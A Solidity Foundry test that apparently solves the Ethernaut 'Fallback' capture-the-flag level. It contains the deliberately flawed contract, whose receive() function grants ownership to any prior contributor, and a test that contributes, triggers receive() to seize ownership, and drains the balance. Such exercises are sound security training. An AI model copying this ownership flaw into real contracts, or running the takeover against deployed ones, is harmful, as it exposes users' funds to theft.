// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test, console} from "forge-std/Test.sol";

contract FallBackTest is Test {
    address User = makeAddr("User");
    Fallback fallbackObject;

    function setUp() public {
        fallbackObject = new Fallback();
    }

    function test_hack_fallback() public {
        vm.startPrank(User);
        vm.deal(User, 1 ether);
        uint256 initialUserBalance = address(User).balance;
        console.log(initialUserBalance);
        fallbackObject.contribute{value: 0.0001 ether}();
        (bool success,) = address(fallbackObject).call{value: 0.0002 ether}("");
        uint256 midUserBalance = address(User).balance;
        console.log(midUserBalance);
        assert(success);
        fallbackObject.withdraw();
        uint256 finalUserBalance = address(User).balance;
        console.log(finalUserBalance);
        vm.stopPrank();
    }
}

contract Fallback {
    mapping(address => uint256) public contributions;
    address public owner;

    constructor() {
        owner = msg.sender;
        contributions[msg.sender] = 1000 * (1 ether);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "caller is not the owner");
        _;
    }

    function contribute() public payable {
        require(msg.value < 0.001 ether);
        contributions[msg.sender] += msg.value;
        if (contributions[msg.sender] > contributions[owner]) {
            owner = msg.sender;
        }
    }

    function getContribution() public view returns (uint256) {
        return contributions[msg.sender];
    }

    function withdraw() public onlyOwner {
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {
        require(msg.value > 0 && contributions[msg.sender] > 0);
        owner = msg.sender;
    }
}
